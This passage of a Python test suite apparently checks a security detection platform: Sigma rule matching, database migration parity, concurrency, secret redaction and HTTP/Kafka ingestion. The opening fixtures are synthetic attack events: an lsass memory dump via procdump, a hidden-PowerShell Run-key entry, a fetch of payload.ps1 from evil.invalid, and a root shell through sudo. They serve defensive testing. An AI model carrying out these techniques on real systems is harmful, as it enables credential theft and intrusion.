        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2001", _normalize_sample("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Tools\procdump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2002", _normalize_sample("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Persist", "Details": "powershell.exe -WindowStyle Hidden"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2003", _normalize_sample("zeek", _zeek_json("http", {"uid": "D42-2003", "method": "GET", "host": "evil.invalid", "uri": "/payload.ps1", "user_agent": "Mozilla/5.0"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004", _normalize_sample("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i", prog="sudo"))),
        *(
            (rid, _normalize_sample("sysmon", _sysmon_process_create_xml(pos[0][0], pos[0][1])))
            for rid, _, pos, _ in (*_T1059_CASES, *_T1218_CASES)
        ),
        *(
            (rid, _normalize_sample("sysmon", _sysmon_xml(pos[0][0], pos[0][1])))
            for rid, _, pos, _ in _DAY40_CALIBRATION_CASES
        ),
        *(
            (rid, _normalize_sample(pos[0][0], pos[0][1]))
            for rid, pos, _ in _build_batch3_calibration_matrix()
        ),
    ]
    matched: set[str] = set()
    for target_rid, ev in probes:
        out = engine.evaluate_event_outcome(ev)
        assert out.rules_executed == 40
        assert out.rule_errors == []
        hits = {r.detector_id for r in out.results}
        assert target_rid in hits
        matched.update(hits)
    assert matched == set(ids_a)

    # Missing-field + benign isolation
    benign_out = engine.evaluate_event_outcome(
        _normalize_sample(
            "suricata",
            _suricata_json({"event_type": "alert", "src_ip": "10.0.1.5", "dest_ip": "93.184.216.34", "alert": {"severity": 1, "action": "allowed", "signature": "ET INFO Benign"}}),
        )
    )
    assert benign_out.results == []

    # Verify HTTP catalog API & status contract parity against 40 rules
    from fastapi.testclient import TestClient

    client = TestClient(create_app())
    st_resp = client.get("/api/v1/detections/rules/sigma/status")
    assert st_resp.status_code == 200
    st_body = st_resp.json()
    assert st_body["runtime_enabled"] is False
    assert st_body["status"] == "disabled"
    assert st_body["catalog_available"] is True
    assert st_body["loaded_rules_count"] == 40
    assert st_body["invalid_rules_count"] == 0

    cat_resp = client.get("/api/v1/detections/rules/sigma?limit=50")
    assert cat_resp.status_code == 200
    cat_body = cat_resp.json()
    assert cat_body["total"] == 40
    assert cat_body["count"] == 40
    assert cat_body["has_more"] is False
    assert {item["rule_id"] for item in cat_body["items"]} == set(ids_a)
    for item in cat_body["items"]:
        assert item["rule_hash"] == hashes_a[item["rule_id"]]


# ---------------------------------------------------------------------------
# 3. PostgreSQL Migrations 001-009 & ORM Schema Parity Verification
# ---------------------------------------------------------------------------


def test_day42_pg_migrations_001_to_009_and_orm_schema_parity() -> None:
    """
    Verify SQL migrations 001-009 parity against live PostgreSQL tables, column
    types, nullability, indexes, unique/check/ON DELETE RESTRICT constraints,
    non-destructive idempotent `_init_db_schema()`, and live constraint rejection.
    """
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    expected_migrations = [
        "001_create_raw_event_envelopes.sql",
        "002_create_normalized_events.sql",
        "003_add_normalized_events_query_indexes.sql",
        "004_create_event_enrichments.sql",
        "005_create_detections.sql",
        "006_add_detection_lifecycle.sql",
        "007_harden_detection_lifecycle_constraints.sql",
        "008_harden_normalized_events_indexes_constraints.sql",
        "009_create_detection_results.sql",
    ]
    assert set(expected_migrations).issubset(
        {p.name for p in _MIGRATIONS_DIR.glob("*.sql")}
    )

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        await _cleanup_day42_pg(pg_fac)

        try:
            # 1. Seed a sentinel row set before repeating _init_db_schema()
            norm_svc = NormalizationService()
            ing_svc = IngestionService(dedup_cache=None)
            sentinel_env = _make_mshta_dual_envelope(f"{_LIVE_SENSOR_PREFIX}sentinel", pid=4210)
            async with pg_fac() as s:
                ing_resp = await ing_svc.ingest_envelope(
                    s, sentinel_env, normalization_service=norm_svc, detection_hook=None
                )
                assert ing_resp.event_id is not None
                sentinel_norm = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == ing_resp.event_id)
                )
                assert sentinel_norm is not None

            bundle = create_sigma_engine_bundle(config=SigmaConfig(enabled=True))
            assert bundle.pipeline_service is not None
            async with pg_fac() as s:
                pipe_out = await bundle.pipeline_service.process_normalized_event(s, sentinel_norm)
                assert pipe_out["created"] == 2
                sentinel_det_ids = sorted(d.detection_id for d in pipe_out["results"])

            # Repeat schema init twice to prove non-destructive idempotency
            global_db_engine.sync_engine.dispose(close=False)
            try:
                await _init_db_schema()
                await _init_db_schema()
            finally:
                await close_db()
                await global_db_engine.dispose()

            async with pg_fac() as s:
                kept_raw = await s.scalar(
                    select(RawEventEnvelope).where(
                        RawEventEnvelope.ingestion_id == sentinel_env["ingestion_id"]
                    )
                )
                kept_norm = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == ing_resp.event_id)
                )
                kept_dets = (
                    await s.scalars(
                        select(DetectionResultRecord)
                        .where(DetectionResultRecord.source_event_id == ing_resp.event_id)
                        .order_by(DetectionResultRecord.detection_id.asc())
                    )
                ).all()
                assert kept_raw is not None and kept_raw.raw_hash == sentinel_env["raw_hash"]
                assert kept_norm is not None and kept_norm.host == sentinel_norm.host
                assert [d.detection_id for d in kept_dets] == sentinel_det_ids

                # 2. Verify all 6 migration tables match SQLAlchemy ORM metadata
                expected_tables = {
                    RawEventEnvelope.__tablename__,
                    NormalizedEvent.__tablename__,
                    EventEnrichment.__tablename__,
                    DetectionRecord.__tablename__,
                    DetectionLifecycleHistoryRecord.__tablename__,
                    DetectionResultRecord.__tablename__,
                }
                assert expected_tables.issubset(set(Base.metadata.tables.keys()))

                live_tables = set(
                    (
                        await s.scalars(
                            text("SELECT tablename FROM pg_tables WHERE schemaname = 'public'")
                        )
                    ).all()
                )
                assert expected_tables.issubset(live_tables)

                # Inspect columns, types & nullability across all 6 tables
                for tbl_name, orm_tbl in Base.metadata.tables.items():
                    col_rows = (
                        await s.execute(
                            text(
                                "SELECT column_name, data_type, character_maximum_length, is_nullable "
                                "FROM information_schema.columns "
                                "WHERE table_schema = 'public' AND table_name = :t"
                            ),
                            {"t": tbl_name},
                        )
                    ).all()
                    pg_cols = {
                        r[0]: {"data_type": r[1], "max_len": r[2], "nullable": r[3] == "YES"}
                        for r in col_rows
                    }
                    assert set(orm_tbl.columns.keys()).issubset(set(pg_cols.keys())), f"Missing cols on {tbl_name}"
                    for col in orm_tbl.columns:
                        assert pg_cols[col.name]["nullable"] == bool(col.nullable), (
                            f"Nullability mismatch on {tbl_name}.{col.name}"
                        )

                # Exact Migration 009 `detection_results` column types
                dr_rows = (
                    await s.execute(
                        text(
                            "SELECT column_name, data_type, character_maximum_length "
                            "FROM information_schema.columns "
                            "WHERE table_schema = 'public' AND table_name = 'detection_results'"
                        )
                    )
                ).all()
                dr_types = {r[0]: (r[1], r[2]) for r in dr_rows}
                expected_dr_types = {
                    "id": ("integer", None),
                    "detection_id": ("character varying", 36),
                    "normalized_event_row_id": ("integer", None),
                    "source_event_id": ("character varying", 36),
                    "ingestion_id": ("character varying", 36),
                    "source_event_ref": ("jsonb", None),
                    "event_timestamp": ("character varying", 64),
                    "detector_type": ("character varying", 32),
                    "detector_id": ("character varying", 128),
                    "detector_version": ("character varying", 64),
                    "severity": ("integer", None),
                    "confidence": ("double precision", None),
                    "matched_indicators": ("jsonb", None),
                    "evidence": ("jsonb", None),
                    "mitre_tactics": ("jsonb", None),
                    "mitre_techniques": ("jsonb", None),
                    "explanation": ("text", None),
                    "explanation_data": ("jsonb", None),
                    "rule_metadata": ("jsonb", None),
                    "raw_score": ("double precision", None),
                    "feature_snapshot": ("jsonb", None),
                    "created_at": ("timestamp with time zone", None),
                    "updated_at": ("timestamp with time zone", None),
                }
                for cname, ctype in expected_dr_types.items():
                    assert dr_types.get(cname) == ctype, f"Type mismatch on detection_results.{cname}: {dr_types.get(cname)}"

                # 3. Verify constraints & ON DELETE RESTRICT FKs
                con_rows = (
                    await s.execute(
                        text(
                            "SELECT conname, contype, confdeltype, conrelid::regclass::text, pg_get_constraintdef(oid) "
                            "FROM pg_constraint WHERE connamespace = 'public'::regnamespace"
                        )
                    )
                ).all()
                by_name = {
                    str(r[0]): {
                        "type": r[1].decode("ascii") if isinstance(r[1], (bytes, bytearray)) else str(r[1]),
                        "del": r[2].decode("ascii") if isinstance(r[2], (bytes, bytearray)) else str(r[2]),
                        "table": str(r[3]),
                        "def": str(r[4]),
                    }
                    for r in con_rows
                }
                assert by_name["uq_detection_results_detection_id"]["type"] == "u"
                assert by_name["uq_detection_results_event_detector"]["type"] == "u"
                assert "(source_event_id, detector_type, detector_id, detector_version)" in by_name["uq_detection_results_event_detector"]["def"]
                assert by_name["fk_detection_results_norm_row"]["type"] == "f"
                assert by_name["fk_detection_results_norm_row"]["del"] == "r"
                assert by_name["fk_detection_results_source_event"]["type"] == "f"
                assert by_name["fk_detection_results_source_event"]["del"] == "r"
                assert by_name["ck_detection_results_severity_range"]["type"] == "c"
                assert by_name["ck_detection_results_confidence_range"]["type"] == "c"
                assert by_name["ck_detection_results_detector_type_valid"]["type"] == "c"

                # Migrations 001-008 key constraints remain intact
                assert by_name["uq_raw_event_envelopes_ingestion_id"]["type"] == "u"
                assert by_name["ck_normalized_events_severity_range"]["type"] == "c"
                assert by_name["ck_normalized_events_source_port_range"]["type"] == "c"
                assert by_name["ck_normalized_events_destination_port_range"]["type"] == "c"
                assert by_name["ck_detections_status_valid"]["type"] == "c"
                assert by_name["uq_dlh_detection_prev_status"]["type"] == "u"
                assert by_name["ck_dlh_valid_transition"]["type"] == "c"
                # All FKs on normalized_events / event_enrichments / detection_lifecycle_history retain RESTRICT
                for fk_row in by_name.values():
                    if fk_row["type"] == "f" and fk_row["table"] in expected_tables:
                        assert fk_row["del"] == "r", f"FK not RESTRICT: {fk_row}"

                # Indexes verification across Migrations 001-009
                pg_indexes = set(
                    (
                        await s.scalars(
                            text("SELECT indexname FROM pg_indexes WHERE schemaname = 'public'")
                        )
                    ).all()
                )
                assert {
                    "idx_detection_results_source_event_id",
                    "idx_detection_results_norm_row_id",
                    "idx_detection_results_detector_id",
                    "idx_detection_results_detector_type",
                    "idx_detection_results_severity",
                    "idx_detection_results_event_timestamp",
                    "idx_detection_results_created_at_id",
                    "idx_normalized_events_host_lower",
                    "idx_normalized_events_metadata_gin",
                    "ix_normalized_events_status",
                    "idx_detections_created_at_id",
                    "idx_dlh_detection_changed_id",
                }.issubset(pg_indexes)

                # 4. Live savepoint enforcement of CHECK & UNIQUE constraints without corrupting sentinel
                for bad_field, bad_val in (
                    ("severity", 0),
                    ("severity", 6),
                    ("confidence", -0.05),
                    ("confidence", 1.05),
                    ("detector_type", "unsupported_ml"),
                ):
                    row_kwargs = {
                        "detection_id": str(uuid4()),
                        "normalized_event_row_id": sentinel_norm.id,
                        "source_event_id": ing_resp.event_id,
                        "ingestion_id": sentinel_env["ingestion_id"],
                        "source_event_ref": {"event_id": ing_resp.event_id, "host": sentinel_norm.host},
                        "event_timestamp": sentinel_norm.event_timestamp,
                        "detector_type": "rule_sigma",
                        "detector_id": str(uuid4()),
                        "detector_version": "1.0.0",
                        "severity": 3,
                        "confidence": 0.9,
                        "matched_indicators": [],
                        "evidence": [],
                        "mitre_tactics": [],
                        "mitre_techniques": [],
                        "rule_metadata": {},
                    }
                    row_kwargs[bad_field] = bad_val
                    with pytest.raises(IntegrityError):
                        async with s.begin_nested():
                            s.add(DetectionResultRecord(**row_kwargs))
                            await s.flush()

                # Sentinel detections still completely intact after failed savepoint checks
                after_count = int(
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.source_event_id == ing_resp.event_id
                        )
                    )
                    or 0
                )
                assert after_count == 2
        finally:
            await _cleanup_day42_pg(pg_fac)
            await pg_engine.dispose()

    asyncio.run(_run())


# ---------------------------------------------------------------------------
# 4. Detection Persistence Concurrency, FK RESTRICT, Redaction & Week 7 Boundary
# ---------------------------------------------------------------------------


def test_day42_pg_persistence_concurrency_fk_redaction_and_week7_contract(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Confirm Day 41 concurrency/FK/redaction hardening holds under 40-rule catalog
    and inspect the existing DetectionResult data contract for Week 7 readiness
    without implementing Week 7 tables, alerts, or Redis dedup keys.
    """
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        await _cleanup_day42_pg(pg_fac)
        try:
            bundle = create_sigma_engine_bundle(config=SigmaConfig(enabled=True))
            assert bundle.pipeline_service is not None
            assert bundle.loaded_rule_count == 40
            norm_svc = NormalizationService()
            ing_svc = IngestionService(dedup_cache=None)

            # Seed one dual-match NormalizedEvent, race 6 HTTP + Kafka workers
            race_env = _make_mshta_dual_envelope(f"{_LIVE_SENSOR_PREFIX}w7-race", pid=4220)
            async with pg_fac() as s:
                r = await ing_svc.ingest_envelope(
                    s, race_env, normalization_service=norm_svc, detection_hook=None
                )
                assert r.event_id is not None
                norm_row = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == r.event_id)
                )
                assert norm_row is not None

            async def _worker() -> Dict[str, Any]:
                async with pg_fac() as ws:
                    return await bundle.pipeline_service.process_normalized_event(ws, norm_row)

            outcomes = await asyncio.gather(*[_worker() for _ in range(6)])
            assert sum(o["created"] for o in outcomes) == 2
            assert sum(o["deduplicated"] for o in outcomes) == 10

            # Verify FK violation raises loudly & never recovers as duplicate
            bogus_record = DetectionResultRecord(
                detection_id=str(uuid4()),
                normalized_event_row_id=999_999_999,
                source_event_id=str(uuid4()),
                ingestion_id=str(uuid4()),
                source_event_ref={"event_id": str(uuid4()), "host": "missing-fk"},
                detector_type="rule_sigma",
                detector_id=str(uuid4()),
                detector_version="1.0.0",
                severity=4,
                confidence=1.0,
            )
            async with pg_fac() as s:
                with pytest.raises(DetectionResultPersistenceError):
                    await persist_detection_result(s, bogus_record)

            # Verify thread-safe cold-start runtime hook initialization once across 6 threads
            monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
            test_app = create_app()
            init_hooks: List[Any] = []
            lock = threading.Lock()

            def _resolve_on_thread() -> None:
                h = resolve_app_runtime_detection_hook(test_app, settings_obj=settings)
                with lock:
                    init_hooks.append(h)

            threads = [threading.Thread(target=_resolve_on_thread) for _ in range(6)]
            for t in threads:
                t.start()
            for t in threads:
                t.join()
            assert len(init_hooks) == 6
            assert all(h is init_hooks[0] and h is not None for h in init_hooks)

            # Verify secret redaction in sanitize_log_text
            raw_err = "postgresql://autosoc:d42@secretpw@localhost:5432/autosoc Authorization: Bearer d42_secret_tok"
            cleaned = sanitize_log_text(raw_err)
            assert "d42@secretpw" not in cleaned and "d42_secret_tok" not in cleaned

            # Inspect persisted DetectionResult fields for future Week 7 alert dedup readiness
            async with pg_fac() as s:
                stored, total = await query_detection_results(s, source_event_id=r.event_id)
                assert total == 2
                for rec in stored:
                    dto = to_detection_result_dto(rec)
                    assert dto.detector_id
                    assert dto.source_event_ref.host == norm_row.host
                    assert dto.source_event_ref.timestamp
                    assert dto.source_event_id == r.event_id
                    # Week 7 key `sha256(detector_id + host + floor(timestamp / dedup_window_seconds))`
                    # depends on detector_id, source_event_ref.host, and parseable event_timestamp.
                    parsed_ev_ts = datetime.fromisoformat(dto.source_event_ref.timestamp.replace("Z", "+00:00"))
                    assert parsed_ev_ts.tzinfo is not None

            # Confirm Phase 3+ tables remain absent from Phase 2 metadata
            assert "investigations" not in Base.metadata.tables
            assert "attack_graphs" not in Base.metadata.tables
        finally:
            await _cleanup_day42_pg(pg_fac)
            await pg_engine.dispose()

    asyncio.run(_run())


# ---------------------------------------------------------------------------
# 5. Controlled HTTP + Kafka End-to-End Pipeline & Runtime Disabled Safety
# ---------------------------------------------------------------------------


def test_day42_controlled_http_kafka_e2e_pipeline_and_default_disabled_safety(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Exercise full Week 6 backend pipeline via HTTP and KafkaIngestionBridge using
    process-scoped opt-in, verifying end-to-end persistence, retrieval via HTTP APIs,
    duplicate/failure handling, and automatic restoration to default disabled state.
    """
    assert Settings(_env_file=None).SIGMA_DETECTION_ENABLED is False
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        live_redis = RedisService()
        await live_redis.connect()
        created_redis_keys: List[str] = []
        await _cleanup_day42_pg(pg_fac)

        try:
            # Verify default disabled behavior BEFORE opt-in: HTTP ingest creates 0 detection rows
            default_app = _make_pg_app(pg_fac)
            default_app.dependency_overrides[get_ingestion_service] = lambda: IngestionService(
                dedup_cache=None
            )
            inert_env = _make_mshta_dual_envelope(f"{_LIVE_SENSOR_PREFIX}inert", pid=4230)
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=default_app), base_url="http://testserver"
            ) as ac:
                r_st = await ac.get("/api/v1/detections/rules/sigma/status")
                assert r_st.status_code == 200
                assert r_st.json()["runtime_enabled"] is False
                assert r_st.json()["http_ingestion_hook_active"] is False
                assert r_st.json()["kafka_ingestion_hook_active"] is False

                r_inert = await ac.post("/api/v1/events/ingest", json=inert_env)
                assert r_inert.status_code == 201
                inert_event_id = r_inert.json()["event_id"]

            async with pg_fac() as s:
                assert (
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.source_event_id == inert_event_id
                        )
                    )
                    == 0
                )

            # Controlled process-scoped opt-in: HTTP + Kafka end-to-end verification
            with monkeypatch.context() as mp:
                mp.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
                active_app = _make_pg_app(pg_fac)
                active_app.dependency_overrides[get_ingestion_service] = lambda: IngestionService(
                    dedup_cache=live_redis
                )

                http_sysmon = _make_mshta_dual_envelope(
                    f"{_LIVE_SENSOR_PREFIX}http-sysmon", pid=4231
                )
                http_benign = _make_benign_suricata_envelope(
                    f"{_LIVE_SENSOR_PREFIX}http-benign", seq=1
                )
                created_redis_keys.extend(
                    [
                        build_raw_hash_dedup_key(http_sysmon["raw_hash"]),
                        build_raw_hash_dedup_key(http_benign["raw_hash"]),
                    ]
                )
                if live_redis.client is not None:
                    await live_redis.client.delete(*created_redis_keys)

                async with httpx.AsyncClient(
                    transport=httpx.ASGITransport(app=active_app), base_url="http://testserver"
                ) as ac:
                    r_sysmon = await ac.post("/api/v1/events/ingest", json=http_sysmon)
                    assert r_sysmon.status_code == 201
                    assert r_sysmon.json()["normalization_status"] == "normalized"
                    sysmon_event_id = r_sysmon.json()["event_id"]

                    # Duplicate ingestion_id -> 409 Conflict, zero extra detection rows
                    r_dup = await ac.post("/api/v1/events/ingest", json=http_sysmon)
                    assert r_dup.status_code == 409

                    r_benign = await ac.post("/api/v1/events/ingest", json=http_benign)
                    assert r_benign.status_code == 201
                    benign_event_id = r_benign.json()["event_id"]

                    # Retrieve detection results via read-only API
                    r_list = await ac.get(
                        f"/api/v1/detections/results?source_event_id={sysmon_event_id}&limit=10"
                    )
                    assert r_list.status_code == 200
                    list_body = r_list.json()
                    assert list_body["total"] == 2
                    assert len(list_body["items"]) == 2
                    for item in list_body["items"]:
                        assert item["feature_snapshot"]["process"]["is_lolbin"] is True
                        assert item["rule_metadata"]["rule_id"] == item["detector_id"]
                        det_id = item["detection_id"]
                        r_detail = await ac.get(f"/api/v1/detections/results/{det_id}")
                        assert r_detail.status_code == 200
                        assert r_detail.json()["detection_id"] == det_id

                    r_benign_list = await ac.get(
                        f"/api/v1/detections/results?source_event_id={benign_event_id}"
                    )
                    assert r_benign_list.status_code == 200
                    assert r_benign_list.json()["total"] == 0

                # KafkaIngestionBridge controlled E2E with 40-rule runtime hook + live PostgreSQL
                hook = resolve_safe_runtime_detection_hook(settings)
                assert hook is not None
                producer = RecordingKafkaProducer()
                consumer = FakeKafkaConsumer()
                bridge = KafkaIngestionBridge(
                    kafka=KafkaService(producer_factory=lambda _c: producer),
                    ingestion_service=IngestionService(dedup_cache=live_redis),
                    detection_hook=hook,
                    session_factory=pg_fac,
                )
                k_zeek_dns = _make_zeek_dns_c2_envelope(
                    f"{_LIVE_SENSOR_PREFIX}kafka-zeek", seq=1
                )
                created_redis_keys.append(build_raw_hash_dedup_key(k_zeek_dns["raw_hash"]))
                if live_redis.client is not None:
                    await live_redis.client.delete(created_redis_keys[-1])

                msg = FakeKafkaMessage(
                    topic=KafkaTopic.RAW_ZEEK.value,
                    value=json.dumps(k_zeek_dns).encode("utf-8"),
                )
                k_out = await bridge.process_message(msg, consumer=consumer)
                assert k_out.outcome == "persisted"
                assert k_out.committed is True
                assert k_out.event_id is not None

                # Duplicate broker replay commits idempotently with zero extra rows
                k_replay = await bridge.process_message(msg, consumer=consumer)
                assert k_replay.outcome == "duplicate_idempotent"
                assert k_replay.committed is True

                async with httpx.AsyncClient(
                    transport=httpx.ASGITransport(app=active_app), base_url="http://testserver"
                ) as ac:
                    r_k_list = await ac.get(
                        f"/api/v1/detections/results?source_event_id={k_out.event_id}"
                    )
                    assert r_k_list.status_code == 200
                    k_items = r_k_list.json()["items"]
                    assert len(k_items) >= 1
                    assert any(
                        it["detector_id"] in {
                            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004",
                            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001",
                            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5002",
                        }
                        for it in k_items
                    )
                    assert k_items[0]["feature_snapshot"]["dns"]["domain_entropy"] > 0

                # Stage 4 detection failure isolation (HTTP + Kafka preserve accepted/normalized events)
                class _FailingHook:
                    async def process_normalized_event(self, *args: Any, **kwargs: Any) -> Any:
                        raise DetectionResultPersistenceError("Simulated Stage 4 persistence failure")

                from app.api.v1.endpoints.events import get_detection_hook

                fail_http_app = _make_pg_app(pg_fac)
                fail_http_app.dependency_overrides[get_ingestion_service] = lambda: IngestionService(
                    dedup_cache=None
                )
                fail_http_app.dependency_overrides[get_detection_hook] = lambda: _FailingHook()
                fail_http_env = _make_mshta_dual_envelope(f"{_LIVE_SENSOR_PREFIX}http-fail", pid=4232)
                async with httpx.AsyncClient(
                    transport=httpx.ASGITransport(app=fail_http_app), base_url="http://testserver"
                ) as ac:
                    r_fail_http = await ac.post("/api/v1/events/ingest", json=fail_http_env)
                    assert r_fail_http.status_code == 201
                    assert r_fail_http.json()["normalization_status"] == "normalized"
                    fail_http_eid = r_fail_http.json()["event_id"]

                fail_bridge = KafkaIngestionBridge(
                    kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
                    ingestion_service=IngestionService(dedup_cache=None),
                    detection_hook=_FailingHook(),
                    session_factory=pg_fac,
                )
                fail_k_env = _make_mshta_dual_envelope(f"{_LIVE_SENSOR_PREFIX}kafka-fail", pid=4233)
                fail_k_out = await fail_bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(fail_k_env).encode("utf-8"),
                    ),
                    consumer=FakeKafkaConsumer(),
                )
                assert fail_k_out.outcome == "persisted"
                assert fail_k_out.committed is True
                assert fail_k_out.event_id is not None

                async with pg_fac() as s:
                    for iso_eid in (fail_http_eid, fail_k_out.event_id):
                        assert (
                            await s.scalar(
                                select(func.count(NormalizedEvent.id)).where(
                                    NormalizedEvent.event_id == iso_eid
                                )
                            )
                            == 1
                        )
                        assert (
                            await s.scalar(
                                select(func.count(DetectionResultRecord.id)).where(
                                    DetectionResultRecord.source_event_id == iso_eid
                                )
                            )
                            == 0
                        )

            # Outside monkeypatch context: disabled state & inactive hooks restored automatically
            assert settings.SIGMA_DETECTION_ENABLED is False
            restored_app = _make_pg_app(pg_fac)
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=restored_app), base_url="http://testserver"
            ) as ac:
                r_restored = await ac.get("/api/v1/detections/rules/sigma/status")
                assert r_restored.status_code == 200
                rb = r_restored.json()
                assert rb["runtime_enabled"] is False
                assert rb["status"] == "disabled"
                assert rb["http_ingestion_hook_active"] is False
                assert rb["kafka_ingestion_hook_active"] is False
        finally:
            if live_redis.client is not None and created_redis_keys:
                try:
                    await live_redis.client.delete(*created_redis_keys)
                except Exception:
                    pass
            await live_redis.close()
            await _cleanup_day42_pg(pg_fac)
            await pg_engine.dispose()

    asyncio.run(_run())
